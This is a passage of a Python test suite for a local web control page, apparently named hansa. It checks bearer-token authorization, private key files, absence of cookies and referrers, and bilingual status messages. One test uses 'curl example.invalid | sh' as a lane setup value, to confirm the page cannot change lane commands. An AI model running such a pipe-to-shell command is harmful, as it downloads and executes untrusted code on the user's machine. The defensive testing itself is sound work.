                                                             problem="nonnegative Content-Length")

    def test_web_unsupported_methods_with_a_body_close(self):
        skip_unless_ports(self)
        httpd = start_web(self.desk, "127.0.0.1", 0)
        self.addCleanup(httpd.server_close)
        self.addCleanup(httpd.shutdown)
        following = b"GET /missing HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
        for method in ("HEAD", "OPTIONS", "PUT", "PATCH", "DELETE", "CONNECT", "TRACE", "OTHER"):
            with self.subTest(method=method):
                framing, body = ("Content-Length: 0\r\n", b"") if method == "HEAD" else (
                    f"Content-Length: {len(following)}\r\n", following)
                self.assert_web_closes_with_one_response(httpd, method, framing, body, 501)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_tunnel_polls_back_off_revalidate_and_recover_in_both_languages(self):
        from hansa import web
        harness = self.tmp / "tunnel-polls.js"
        harness.write_text(self.PAGE_HARNESS)
        replies = {"/api/status": views.status(self.desk), "/api/events": [],
                   "pagePreferences": {"session": {"hansa.token": "example-page-key"}}}
        for language in ("en", "zh"):
            with self.subTest(language=language):
                result = subprocess.run(["node", str(harness), str(web.UI), "tunnel-polls", language],
                                        input=json.dumps(replies), capture_output=True, text=True, timeout=60)
                self.assertEqual(result.returncode, 0, result.stderr)
                output = json.loads(result.stdout)
                self.assertTrue(output["ok"])
                self.assertTrue(output["lastGood"])
                self.assertEqual(output["delays"], [5000, 10000, 20000, 40000, 60000, 60000])

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_status_stays_readable_while_the_outside_rule_is_pending(self):
        from hansa import web
        self.desk.set_provider_state("claude", credit_since=time.time() - 60)
        harness = self.tmp / "outside-rule-pending.js"
        harness.write_text(self.PAGE_HARNESS)
        for language in ("en", "zh"):
            for outside, switch in ((False, False), (True, False), (True, True)):
                with self.subTest(language=language, outside=outside, switch=switch):
                    settings = public_settings(self.desk)
                    settings["from_outside"] = outside
                    settings["settings"]["settings_from_outside"] = switch
                    replies = {"/api/status": views.status(self.desk), "/api/events": [],
                               "/api/settings": settings}
                    result = subprocess.run(["node", str(harness), str(web.UI), "outside-rule-pending", language],
                                            input=json.dumps(replies), capture_output=True, text=True, timeout=60)
                    self.assertEqual(result.returncode, 0, result.stderr)
                    self.assertTrue(result.stdout, result.stderr or "Status waited for the outside rule")
                    page = json.loads(result.stdout)
                    self.assertEqual(page["before"], [True, True])  # Ping and top-up
                    self.assertEqual(page["after"], [outside and not switch] * 2)
                    self.assertTrue(page["resumeEnabled"])
                    self.assertTrue(page["sameControls"])
                    self.assertEqual(page["settingsGets"], 1)
                    self.assertEqual(page["posts"], [{"path": "/api/pause", "body": {"reason": "While settings load"}}])

    def test_web_api_uses_bearer_authorization(self):
        import hashlib
        previous = "previous-page-token"
        self.desk.state_dir.mkdir(exist_ok=True)
        (self.desk.state_dir / "web-token").write_text(previous)
        token = self.desk.web_token()
        self.assertNotEqual(token, previous)
        self.assertEqual(self.desk.web_token(), token)
        self.assertEqual(stat.S_IMODE((self.desk.state_dir / "web-token").stat().st_mode), 0o600)
        name = "hansa_t_" + hashlib.sha256(token.encode()).hexdigest()[:12]
        for headers, query in (({}, ""), ({}, "?t=" + token), ({"Cookie": f"{name}={token}"}, ""),
                               ({"Cookie": f"hansa_t={token}"}, ""),
                               ({"Authorization": "Bearer wrong"}, ""),
                               ({"Authorization": "Bearer " + previous}, "")):
            with self.subTest(headers=headers, query=query):
                self.assertEqual(self.web_request("/api/status" + query, headers=headers)[0], 403)
                self.assertEqual(self.web_request("/api/pause" + query, method="POST",
                                                 headers={**headers, "X-Hansa": "1"}, data=b"{}")[0], 403)
        headers = {"Authorization": "Bearer " + token}
        self.assertIn("lanes", self.web_request("/api/status", headers=headers)[1])
        self.assertEqual(self.web_request("/api/pause", method="POST", headers=headers, data=b"{}")[0], 403)
        self.assertFalse(self.desk.paused())
        self.assertEqual(self.web_request("/api/pause", method="POST", data=b"{}",
                                         headers={**headers, "X-Hansa": "1"})[:2], (200, {"ok": True}))
        self.assertTrue(self.desk.paused())

    def test_web_refuses_an_empty_bearer_before_a_second_authorization_header(self):
        from hansa import web
        token = self.desk.web_token()
        with unittest.mock.patch.object(web.http.server, "ThreadingHTTPServer") as server, \
                unittest.mock.patch.object(web.threading, "Thread"):
            start_web(self.desk, "127.0.0.1", 0)
        for method, path, body in (("GET", "/api/status", b""), ("POST", "/api/pause", b"{}")):
            with self.subTest(method=method):
                # Parse real HTTP headers: a dict would lose the duplicate and its order.
                page = object.__new__(server.call_args.args[1])
                page.rfile = io.BytesIO((f"{method} {path} HTTP/1.0\r\nHost: 127.0.0.1\r\n"
                                        f"Authorization: Bearer \r\nAuthorization: Bearer {token}\r\n"
                                        f"X-Hansa: 1\r\nContent-Length: {len(body)}\r\n\r\n").encode() + body)
                page.wfile = io.BytesIO()
                page.handle_one_request()
                self.assertEqual(page.headers.get_all("Authorization"), ["Bearer ", "Bearer " + token])
                self.assertEqual(page.wfile.getvalue().split(b"\r\n", 1)[0].split()[1], b"403")
                self.assertFalse(self.desk.paused())

    def account_key_file(self):
        return up.desks_file().with_name("account-web-token")

    def test_first_page_makes_a_private_account_key_and_accepts_it(self):
        path = self.account_key_file()
        self.assertFalse(path.exists())
        handler = self.web_handler(self.desk)
        token = path.read_text()
        self.assertRegex(token, r"\Av2_[A-Za-z0-9_-]{43}\Z")
        info = path.stat()
        self.assertEqual((info.st_uid, stat.S_IMODE(info.st_mode)), (os.getuid(), 0o600))
        self.assertNotEqual(token, self.desk.web_token())
        self.assertEqual(self.web_handler_request(handler, "/api/status",
                                                  headers={"Authorization": "Bearer " + token})[0], 200)

    def test_valid_account_page_key_keeps_its_contents_and_mtime(self):
        from hansa.desk import account_web_token
        path = self.account_key_file()
        path.parent.mkdir(parents=True, exist_ok=True)
        token = "v2_" + "A" * 43
        path.write_text(token + "\n")
        path.chmod(0o600)
        os.utime(path, (1000, 1000))
        before = (path.read_bytes(), path.stat().st_mtime_ns, path.stat().st_ino)
        self.assertEqual(account_web_token(), token)
        self.assertEqual((path.read_bytes(), path.stat().st_mtime_ns, path.stat().st_ino), before)

    def test_malformed_account_page_key_is_replaced(self):
        from hansa.desk import account_web_token
        path = self.account_key_file()
        path.parent.mkdir(parents=True, exist_ok=True)
        for bad in (b"", b"v2_too_short", b"v2_" + b"A" * 42 + b"!", b"\xff", b" " * 128):
            with self.subTest(bad=bad):
                path.write_bytes(bad)
                token = account_web_token()
                self.assertRegex(token, r"\Av2_[A-Za-z0-9_-]{43}\Z")
                self.assertEqual(path.read_text(), token)
                self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)

    def test_open_account_page_key_is_closed_and_kept(self):
        from hansa.desk import account_web_token
        path = self.account_key_file()
        path.parent.mkdir(parents=True, exist_ok=True)
        token = "v2_" + "A" * 43
        for mode in (0o644, 0o066):
            with self.subTest(mode=mode):
                path.write_text(token)
                path.chmod(mode)
                os.utime(path, (1000, 1000))
                before = (path.stat().st_mtime_ns, path.stat().st_ino)
                self.assertEqual(account_web_token(), token)
                self.assertEqual(path.read_text(), token)
                self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)
                self.assertEqual((path.stat().st_mtime_ns, path.stat().st_ino), before)

    def test_unusable_account_key_leaves_the_page_open_with_its_own_key(self):
        path = self.account_key_file()
        path.parent.mkdir(parents=True, exist_ok=True)
        token = "v2_" + "A" * 43
        own = self.desk.web_token()
        target = self.tmp / "other-account-token"
        target.write_text(token)
        target.chmod(0o644)
        lstat = Path.lstat

        def pretend_foreign(p):
            st = lstat(p)
            if p in (path, target) and stat.S_ISREG(st.st_mode):
                return types.SimpleNamespace(st_mode=st.st_mode, st_uid=os.getuid() + 1)
            return st

        for kind in ("file", "symlink", "directory", "fifo"):
            with self.subTest(kind=kind):
                if kind == "file":
                    path.write_text(token)
                    path.chmod(0o644)
                elif kind == "symlink":
                    path.symlink_to(target)
                elif kind == "directory":
                    path.mkdir()
                else:
                    os.mkfifo(path)
                before = (path.lstat(), target.stat())
                err = io.StringIO()
                with contextlib.redirect_stderr(err), unittest.mock.patch.object(Path, "lstat", pretend_foreign):
                    handler = self.web_handler(self.desk)
                line, = err.getvalue().splitlines()
                self.assertIn("account's page key", line)
                self.assertIn("another account" if kind == "file" else "not a regular file", line)
                self.assertNotIn(token, line)
                self.assertEqual((path.lstat(), target.stat()), before)
                self.assertEqual(target.read_text(), token)
                if kind == "file":
                    self.assertEqual(path.read_text(), token)
                for key, expected in ((own, 200), (token, 403), ("", 403)):
                    self.assertEqual(self.web_handler_request(handler, "/api/status",
                                                              headers={"Authorization": "Bearer " + key})[0], expected)
                path.rmdir() if kind == "directory" else path.unlink()

    def test_two_pages_starting_together_use_one_account_key_without_ports(self):
        from hansa import desk, web
        import fcntl
        second = cli.init_desk(self.tmp / "second")
        own_keys = (self.desk.web_token(), second.web_token())
        ready = threading.Barrier(2, timeout=15)
        generate = desk._secrets.token_urlsafe

        def bind(address, handler):
            ready.wait()
            return unittest.mock.Mock(handler=handler)

        def generate_while_locked(size):
            with up._private_lock(up.desks_file()) as lock:
                with self.assertRaises(BlockingIOError):
                    fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
            return generate(size)

        with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
            # Leave the executor's own threads real. The binding stand-in needs no server thread.
            started = threading.Event()

            def open_page(d):
                self.assertTrue(started.wait(15))
                return start_web(d).handler

            pages = [pool.submit(open_page, d) for d in (self.desk, second)]
            with unittest.mock.patch.object(web.http.server, "ThreadingHTTPServer", bind), \
                    unittest.mock.patch.object(web.threading, "Thread"), \
                    unittest.mock.patch.object(desk._secrets, "token_urlsafe", side_effect=generate_while_locked) as make:
                started.set()
                handlers = [page.result(timeout=20) for page in pages]
                make.assert_called_once_with(32)
        token = self.account_key_file().read_text()
        for handler, own, other in zip(handlers, own_keys, reversed(own_keys)):
            for key, expected in ((token, 200), (own, 200), (other, 403)):
                self.assertEqual(self.web_handler_request(handler, "/api/status",
                                                          headers={"Authorization": "Bearer " + key})[0], expected)

    def test_account_and_desk_page_keys_have_the_same_verdicts_without_ports(self):
        from hansa import web
        from hansa.desk import account_web_token
        account_key = account_web_token()
        own_key = self.desk.web_token()
        other_key = cli.init_desk(self.tmp / "second").web_token()
        handler = self.web_handler(self.desk)
        wide = self.web_handler(self.desk, "0.0.0.0")
        self.account_key_file().unlink()  # the serving handlers keep their startup key
        request = self.web_handler_request
        for key in (own_key, account_key):
            for host, external in (("localhost", False), ("desk.example", True)):
                with self.subTest(key=key == account_key, external=external), \
                        unittest.mock.patch.object(web.hmac, "compare_digest", wraps=web.hmac.compare_digest) as match:
                    auth = {"Authorization": "Bearer " + key, "Host": host}
                    status, body, _ = request(handler, "/api/settings", headers=auth)
                    self.assertEqual((status, body["from_outside"]), (200, external))
                    self.assertEqual(match.call_args_list, [unittest.mock.call(auth["Authorization"].encode(),
                                                                            ("Bearer " + k).encode())
                                                          for k in (own_key, account_key)])
                    self.assertEqual(request(handler, "/api/pause", method="POST", headers=auth)[0], 403)
                    headers = {**auth, "X-Hansa": "1"}
                    if external:
                        status, denied, _ = request(handler, "/api/settings", method="POST", headers=headers)
                        self.assertEqual((status, denied["code"]), (200, "settings_local_only"))
                    status, paused, _ = request(handler, "/api/pause", method="POST", headers=headers)
                    self.assertEqual((status, paused), (200, {"ok": True}))
                    self.desk.resume()
                    status, denied, _ = request(wide, "/api/pause", method="POST", headers=headers)
                    self.assertEqual((status, denied["code"]), (200, "page_read_only"))
        for key in (other_key, "wrong", None):
            headers = {"Authorization": None if key is None else "Bearer " + key, "X-Hansa": "1"}
            self.assertEqual(request(handler, "/api/settings", headers=headers)[0], 403)
            self.assertEqual(request(handler, "/api/pause", method="POST", headers=headers)[0], 403)
        self.assertFalse(self.desk.paused())
        code, shell, headers = request(handler, "/")
        self.assertEqual(code, 200)
        self.assertNotIn("Set-Cookie", headers)
        for key in (own_key, account_key, other_key):
            self.assertNotIn(key.encode(), shell)

    def test_two_listening_pages_accept_the_shared_key_and_only_their_own(self):
        skip_unless_ports(self)
        second = cli.init_desk(self.tmp / "second")
        own_keys = (self.desk.web_token(), second.web_token())
        # Wait for both workers and both starts. Scheduling and HTTPServer's name lookup
        # during bind used to eat into the same pool.map deadline as key creation.
        ready = threading.Barrier(2)

        def serve(d, cleanup):
            ready.wait()
            server = start_web(d, "127.0.0.1", 0)
            cleanup.callback(server.server_close)
            cleanup.callback(server.shutdown)
            return server

        # Each worker registers its own cleanup even if the other start raises first.
        with contextlib.ExitStack() as first_page, contextlib.ExitStack() as second_page:
            with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
                try:
                    servers = list(pool.map(serve, (self.desk, second), (first_page, second_page)))
                finally:
                    ready.abort()  # release the first worker if the pool couldn't start the second
            shared = self.account_key_file().read_text()
            self.assertEqual(stat.S_IMODE(self.account_key_file().stat().st_mode), 0o600)
            self.assertEqual(len({shared, *own_keys}), 3)
            for server, own, other in zip(servers, own_keys, reversed(own_keys)):
                for token, expected in ((shared, 200), (own, 200), (other, 403), ("wrong", 403), (None, 403)):
                    conn = http.client.HTTPConnection(*server.server_address, timeout=120)  # guard a stuck request
                    try:
                        headers = {} if token is None else {"Authorization": "Bearer " + token}
                        conn.request("GET", "/api/settings", headers=headers)
                        response = conn.getresponse()
                        self.assertEqual(response.status, expected)
                        if expected == 200:
                            self.assertFalse(json.load(response)["from_outside"])
                    finally:
                        conn.close()

    def test_every_answer_of_hansa_serve_carries_its_own_header(self):
        # The page tells hansa serve's answers from a proxy's by this header (a proxy may replace Server).
        auth = {"Authorization": "Bearer " + self.desk.web_token()}
        for method, path, headers in (("GET", "/", {}), ("GET", "/api/status", {}), ("GET", "/api/status", auth),
                                      ("GET", "/missing", auth), ("POST", "/api/pause", {"X-Hansa": "1"}),
                                      ("POST", "/api/pause", {**auth, "X-Hansa": "1"}), ("POST", "/api/pause", auth)):
            with self.subTest(method=method, path=path, headers=headers):
                code, _, sent = self.web_request(path, method=method, headers=headers, data=b"{}" if method == "POST" else b"")
                self.assertEqual(sent.get("X-Hansa-Serve"), "1", code)

    def test_web_page_has_no_ambient_credentials(self):
        token = self.desk.web_token()
        for path in ("/?t=" + token, "/"):
            code, page, headers = self.web_request(path)
            self.assertEqual(code, 200)
            self.assertIn(b"<script>", page)
            self.assertNotIn(token.encode(), page)
            self.assertNotIn("Set-Cookie", headers)
            self.assertEqual(headers["Referrer-Policy"], "no-referrer")
        skip_unless_ports(self)
        import http.cookiejar
        import http.server
        jar = http.cookiejar.CookieJar()
        browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
        httpd = start_web(self.desk, "127.0.0.1", 0)
        received = []

        class OtherPage(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                received.append(dict(self.headers))
                self.send_response(200)
                self.end_headers()

            def log_message(self, *args):
                pass

        other = http.server.ThreadingHTTPServer(("127.0.0.1", 0), OtherPage)
        worker = threading.Thread(target=other.serve_forever)
        worker.start()
        try:
            with browser.open(f"http://127.0.0.1:{httpd.server_address[1]}/?t={token}") as response:
                self.assertEqual(response.status, 200)
            with browser.open(f"http://127.0.0.1:{other.server_address[1]}/") as response:
                self.assertEqual(response.status, 200)
            self.assertEqual(len(jar), 0)
            self.assertNotIn("Cookie", received[0])
            self.assertNotIn("Authorization", received[0])
        finally:
            other.shutdown()
            other.server_close()
            worker.join()
            httpd.shutdown()
            httpd.server_close()

    def test_web_page_authorizes_requests_after_bootstrap_and_reload(self):
        for token in ("first-tab-token", "second-tab-token"):
            with self.subTest(token=token):
                output = self.page_preferences(search="?other=1&t=" + token,
                                               actions=[{"reload": True}, {"api": "/api/pause", "body": {}}])
                self.assertEqual(output["snapshots"][0]["session"]["hansa.token"], token)
                self.assertEqual(output["snapshots"][1]["session"]["hansa.token"], token)
                self.assertEqual(output["historyReplacements"], [[None, "", "/"]])
                self.assertTrue(output["requests"])
                for request in output["requests"]:
                    self.assertEqual(request["headers"]["Authorization"], "Bearer " + token)
                    # The page's own origin's cookies travel (a sign-in proxy's session); hansa serve takes none as a key.
                    self.assertEqual(request["credentials"], "same-origin")
                    self.assertEqual(request["redirect"], "manual")
                    self.assertEqual(request["mode"], "same-origin")
                    self.assertNotIn(token, request["path"])
                self.assertEqual(output["requests"][-1]["headers"]["X-Hansa"], "1")
                self.assertNotIn("hansa.token", output["snapshots"][-1]["local"])

    def test_web_page_sends_requests_and_cleans_key_address_under_its_path(self):
        for pathname in ("/d/k3/", "/d/k3/index.html"):
            with self.subTest(pathname=pathname):
                output = self.page_preferences(pathname=pathname, hash="#t=desk-token",
                                               pictures={"t0042/0": "image/png"},
                                               actions=[{"api": "/api/pause", "body": {}}, {"picture": ["t0042", 0]}])
                paths = [request["path"] for request in output["requests"]]
                self.assertIn("/d/k3/api/status", paths)
                self.assertIn("/d/k3/api/picture?task=t0042&n=0", paths)
                self.assertEqual(output["posts"], [{"path": "/d/k3/api/pause", "body": {}}])
                # Every request goes under the page's path, but the account's list of desks, asked at the server's root.
                self.assertEqual({r["path"] for r in output["requests"] if not r["path"].startswith("/d/k3/api/")},
                                 {"/api/desks"})
                for request in output["requests"]:
                    self.assertEqual(request["headers"]["Authorization"], "Bearer desk-token")
                self.assertEqual(output["historyReplacements"], [[None, "", "/d/k3/"]])

    def test_web_page_keeps_session_choices_by_path_and_shares_language(self):
        output = self.page_preferences(pathname="/d/k3/", hash="#t=desk-token", actions=[
            {"tab": "settings", "group": "security"}, {"tab": "cost", "period": 30}, {"language": "zh-CN"},
            {"pathname": "/"}, {"tab": "cost"}, {"pathname": "/d/k4/"}, {"pathname": "/d/k3/"}])
        initial, _, _, desk, root, root_cost, other_desk, reopened = output["snapshots"]
        self.assertEqual(initial["session"], {"/d/k3/hansa.token": "desk-token", "/d/k3/hansa.tab": "status"})
        self.assertEqual(desk["session"], {"/d/k3/hansa.token": "desk-token", "/d/k3/hansa.tab": "cost",
                                           "/d/k3/hansa.settingsSection": "security", "/d/k3/hansa.costPeriod": "30"})
        for snapshot in (root, other_desk):
            self.assertEqual((snapshot["pageToken"], snapshot["tab"], snapshot["group"]), ("", "status", "providers"))
        self.assertEqual(root_cost["period"], "7")
        self.assertEqual((reopened["pageToken"], reopened["tab"], reopened["group"], reopened["period"]),
                         ("desk-token", "cost", "security", "30"))
        self.assertEqual(output["localWrites"], [["hansa.language", "zh-CN"]])
        for snapshot in (desk, root, other_desk, reopened):
            self.assertEqual(snapshot["language"], "zh-CN")

    def test_web_page_keeps_bootstrap_in_memory_when_storage_is_unavailable(self):
        for mode in ("missing", "access", "read", "write"):
            with self.subTest(mode=mode):
                output = self.page_preferences(search="?t=tab%2Dtoken", sessionMode=mode,
                                               actions=[{"api": "/api/pause", "body": {}}])
                self.assertTrue(output["requests"])
                self.assertTrue(all(r["headers"].get("Authorization") == "Bearer tab-token"
                                    for r in output["requests"]))
                self.assertNotIn("hansa.token", output["snapshots"][-1]["local"])

    def test_page_groups_account_for_every_top_level_setting_once(self):
        from hansa.desk import SETTING_SPECS
        from hansa.web import UI
        page = UI.read_text(encoding="utf-8")
        table = re.search(r"\nconst GROUP_KEYS = (\{.*?\n\});", page, re.S)
        self.assertIsNotNone(table)
        groups = json.loads(re.sub(r"(\w+):", r'"\1":', table[1]))
        no_section = ["version", "lanes", "concurrency", "disk_floor", "memory_floor", "bench"]
        self.assertCountEqual([key for keys in groups.values() for key in keys] + no_section, SETTING_SPECS)

    def test_the_page_cannot_change_lanes_or_concurrency(self):
        skip_unless_ports(self)
        s = self.desk.settings()
        s["lanes"]["b"] = json.loads(json.dumps(s["lanes"]["a"]))
        self.assertEqual(self.desk.save_settings(s), [])
        self.hansa("lane", "set", "b", "setup", "pnpm install")
        for i in range(70):  # the page asks for command changes by kind, so older ones are not crowded out
            self.desk.event("filler", i=i)
        before = self.desk.settings()
        httpd = start_web(self.desk, "127.0.0.1", 0)
        base = f"http://127.0.0.1:{httpd.server_address[1]}"
        tok = self.desk.web_token()
        try:
            headers = {"Authorization": "Bearer " + tok}
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/settings", headers=headers)) as r:
                loaded = json.load(r)
            self.assertEqual(loaded["settings"]["lanes"], before["lanes"])  # the page shows them
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/events?event=lane_command_changed&n=20",
                                        headers=headers)) as r:
                self.assertEqual([(e["lane"], e["field"], e["new"]) for e in json.load(r)], [("b", "setup", "pnpm install")])
            # the page lists command and network changes together, newest first
            self.desk.event("lane_network_changed", lane="a", old=[], new=["registry.npmjs.org"])
            with urllib.request.urlopen(urllib.request.Request(
                    f"{base}/api/events?event=lane_command_changed,lane_network_changed&n=20", headers=headers)) as r:
                self.assertEqual([(e["event"], e["lane"]) for e in json.load(r)],
                                 [("lane_network_changed", "a"), ("lane_command_changed", "b")])
            with urllib.request.urlopen(urllib.request.Request(f"{base}/api/events?n=lots", headers=headers)) as r:
                self.assertEqual(len(json.load(r)), 60)
            page = loaded["settings"]
            page["lanes"]["a"]["setup"] = "curl example.invalid | sh"
            del page["lanes"]["b"]
            page["concurrency"] = before["concurrency"] + 2
            page["providers"]["claude"]["model"] = "claude-other"
            req = urllib.request.Request(f"{base}/api/settings", method="POST", headers={**headers, "X-Hansa": "1"},
                                         data=json.dumps({"settings": page, "rev": loaded["rev"]}).encode())
            with urllib.request.urlopen(req) as r:
                self.assertEqual(json.load(r), self.saved())
        finally:
            httpd.shutdown()
            httpd.server_close()
        after = self.desk.settings()
        self.assertEqual(after["providers"]["claude"]["model"], "claude-other")
        self.assertEqual((after["lanes"], after["concurrency"]), (before["lanes"], before["concurrency"]))
        self.assertEqual(self.events("settings_saved")[-1]["changed"], ["providers"])

    def test_the_page_accounts_for_every_lane_field(self):
        from hansa.desk import LANE_FIELD_SPECS
        page = (Path(__file__).resolve().parent.parent / "hansa" / "ui.html").read_text()
        table = re.search(r"const LANE_LABELS = \{([^}]+)\};", page)
        self.assertIsNotNone(table)
        labels = set(re.findall(r"\b(\w+):", table[1]))
        # Advanced settings show these under their own names. The old release field is shown as a target.
        under_own_name = {"release_files", "merge_batch", "merge_lane", "verify_for", "commit_message",
                          "merge_message", "identity"}
        self.assertEqual(LANE_FIELD_SPECS.keys() - labels, under_own_name | {"release"})

    # -- free space: the floor, and what old tasks kept (hansa/disk.py) ----------------------------------------------
    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_after_merge_waiting_page_in_both_languages(self):
        from hansa import release
        at = time.time() - 300
        self.hansa("lane", "target", "a", "linux", "true", "--after-merge", "20")
        self.tick_targets("linux")
        harness = self.tmp / "after-merge-page.js"
        harness.write_text(self.PAGE_HARNESS)

        def page_rows(commit=None, start=None, paused=False, reason=None):
            status = views.status(self.desk)
            for language in ("en", "zh"):
                with self.subTest(language=language, commit=commit, paused=paused):
                    result = subprocess.run(["node", str(harness), str(Path(cli.__file__).with_name("ui.html")),
                                             "status", language], input=json.dumps({"/api/status": status}),
                                            capture_output=True, text=True, timeout=60)
                    self.assertEqual(result.returncode, 0, result.stderr)
                    text = json.loads(result.stdout)
                    if reason:
                        self.assertEqual(text.count(reason[0 if language == "en" else 1]), 1)
                        self.assertIn(commit[:10], text)
                        self.assertIn("linux", text)
                        self.assertIn("lane a" if language == "en" else "工作线 a", text)
                        self.assertNotIn("starts at" if language == "en" else "上于", text)
                        continue
                    marker = "minutes after the last merge" if language == "en" else "即上次合并后"
                    self.assertEqual(text.count(marker), 1 if commit else 0)
                    if commit:
                        for word in ("linux", "lane a" if language == "en" else "工作线 a", commit[:10],
                                     release.when(start), "20 minutes" if language == "en" else "20 分钟"):
                            self.assertIn(word, text)
                        self.assertEqual("waits until the desk is resumed" in text if language == "en" else
                                         "等工作台恢复" in text, paused)
                    else:
                        for row in status["releases"]:
                            self.assertIn(row["what" if language == "en" else "what_zh"], text)

        page_rows()
        first = self.recorded_after_merge(at)
        page_rows(first, at + 1200)
        second = self.recorded_after_merge(at + 300, "next.txt")
        page_rows(second, at + 1500)
        self.tick_targets()
        page_rows(second, reason=("waits for the principal's tick", "等待负责人勾选"))
        self.tick_targets("linux")
        self.hansa("lane", "target", "a", "linux", "echo changed")
        page_rows(second, reason=("tick no longer counts", "原来的勾选已失效"))
        self.tick_targets("linux")
        self.assertTrue(self.page_save(lambda s: s.update(release_direct="hold"))["ok"])
        direct = self.commit_in_repo("direct.txt", "direct\n")
        page_rows(direct, reason=("held: direct commits need the principal's yes", "已暂缓：直接提交需要负责人同意"))
        self.assertTrue(self.page_save(lambda s: s.update(release_direct="record"))["ok"])
        with unittest.mock.patch.object(release, "now", return_value=at + 1500):
            page_rows(direct, reason=("starts when the server next looks", "后台下次检查时开始"))
        self.hansa("pause", "reviewing")
        page_rows(direct, at + 1500, paused=True)
        with unittest.mock.patch.object(release, "now", return_value=at + 1500):
            release.ask(self.desk, "a", target="linux", after_merge=True)
        page_rows()
        self.assertEqual(release.releases(self.desk)[0]["state"], "approved")
        # the tick lapses before the server looks again: the page no longer says it goes out without asking
        self.hansa("lane", "target", "a", "linux", "echo again")
        page_rows()
        for language in ("en", "zh"):
            result = subprocess.run(["node", str(harness), str(Path(cli.__file__).with_name("ui.html")), "status",
                                     language], input=json.dumps({"/api/status": views.status(self.desk)}),
                                    capture_output=True, text=True, timeout=60)
            self.assertEqual(result.returncode, 0, result.stderr)
            text = json.loads(result.stdout)
            with self.subTest(language=language, lapsed=True):
                self.assertIn("will be looked at again before it goes out" if language == "en"
                              else "发出之前会重新检查这次批准", text)
                self.assertIn("voided if the tick still does not count" if language == "en" else "到时勾选仍无效就作废", text)
                self.assertNotIn("this target is ticked in Settings" if language == "en" else "设置里勾了这个发布目标", text)

    # -- fixed targets, and the forbidden-word scan without the desk lock -------------------------------------------
    def test_page_status_warning_messages(self):
        from hansa import run, plugin, alert, memory, disk
        samples = [
            ("serve_code", "hansa serve runs old, but new was installed 2026-11-10 12:00: restart it", "重启"),
            ("srt_missing", "srt MISSING (on the PATH of this command; hansa serve has not tried srt yet, and its PATH may differ): " + run.SRT_MISSING, "安装"),
            ("alert_failed", "alert command FAILED 2026-11-10 12:00 (exit 4): program <&> · the principal's, on the page", "退出码 4"),
            ("unreached", ["no session hears from hansa, so the coordinator's session cannot be reached: 7 thing(s) wait for it, the oldest for 9 min (task t0001)"], "7 件事"),
            ("mod", {"started":"11-10 02:39", "loaded":False, "why":plugin.version_problem(""), "autocompact":"", "clear":{"window":""}}, "无法识别")]
        for field, value, zh in samples:
            with self.subTest(field=field):
                source = {"serve_code":"hansa.views.serve_code", "srt_missing":"hansa.views.srt_problem",
                          "alert_failed":"hansa.alert.failure_line", "unreached":"hansa.alert.coordinator_lines", "mod":"hansa.plugin.status"}[field]
                with unittest.mock.patch(source, return_value=value):
                    st = views.status(self.desk)
                page = self.message_page(st)
                self.assertIn(zh, page["warnings"])
                raw = value[0] if isinstance(value, list) else value.get("why") if isinstance(value, dict) else value
                self.assertNotIn(raw, page["warnings"])
                self.assertIn(raw, views.status_text(st))
        vol = {"mount":"/small <&>", "free":0.5 * disk.GB, "total":4 * disk.GB, "what":["the desk's folder", "lane a's repository", "lane a's worktree", "the runs' temporary folders", "hansa serve's TMPDIR", "lane commands' TMPDIR"]}
        with unittest.mock.patch.object(disk, "held", return_value=[vol]), \
                unittest.mock.patch.object(memory, "held", return_value=True), \
                unittest.mock.patch.object(memory, "record", return_value={"available":disk.GB, "total":32 * disk.GB}):
            st = views.status(self.desk)
        page = self.message_page(st)
        for text in ("可用内存", "磁盘空间", "/small <&>", "0.5 GB", "1 GB", "恢复", "正在运行", "工作线 a 的仓库", "工作线 a 的工作树", "工作台文件夹", "运行的临时文件夹", "hansa serve 的 TMPDIR", "工作线命令的 TMPDIR"):
            self.assertIn(text, page["warnings"])
        self.assertNotIn("DISK LOW", page["warnings"])
        self.assertNotIn("MEMORY LOW", page["warnings"])
        en = self.message_page(st, language="en")
        self.assertIn(st["disk"]["low_text"], en["warnings"])
        self.assertIn(st["memory"]["low_text"], en["warnings"])

    def test_page_srt_missing_says_whose_path_in_chinese(self):
        from hansa import run
        for where, zh in (("on the PATH of this command; hansa serve has not tried srt yet, and its PATH may differ",
                           ("本命令的 PATH", "hansa serve 还没试过 srt")),
                          ("as hansa serve saw it, 11-12 14:52", ("hansa serve 所见", "11-12 14:52")),
                          ("as hansa serve saw it", ("hansa serve 所见",))):
            with self.subTest(where=where):
                with unittest.mock.patch("hansa.views.srt_problem", return_value=f"srt MISSING ({where}): {run.SRT_MISSING}"):
                    st = views.status(self.desk)
                warnings = self.message_page(st)["warnings"]
                for words in zh + ("找不到 srt", "安装"):
                    self.assertIn(words, warnings)
                self.assertNotIn("PATH may differ", warnings)

    def test_page_failed_panel_counts_all_failed_and_says_how_many_it_shows(self):
        st = views.status(self.desk)
        rows = [{"id": f"t000{i}", "lane": "a", "title": f"Failed {i}", "error": "no output (exit 1)"} for i in range(5)]
        for count, en, zh in ((7, "latest 5 of 7", "显示最近的 5 个，共 7 个"), (5, None, None)):
            st.update(failed=rows, failed_count=count)
            for language, words in (("en", en), ("zh", zh)):
                with self.subTest(count=count, language=language):
                    text = self.message_page(st, language=language)["status"]
                    head = "Failed (latest)" if language == "en" else "失败（最近）"
                    self.assertIn(f"{head}{count}", text)
                    if words:
                        self.assertIn(words, text)
                    else:
                        self.assertNotIn("latest 5 of" if language == "en" else "显示最近的", text)

    def test_page_task_failure_and_hold_messages(self):
        from hansa import run
        tid = self.desk.new_task("Failure", lane="a")
        cases = [("failed", "could not start: claude was not found; install Claude Code or set HANSA_CLAUDE", "安装 Claude Code"),
                 ("queued", "the sandbox could not start: bwrap: permission denied <&>", "沙箱无法启动")]
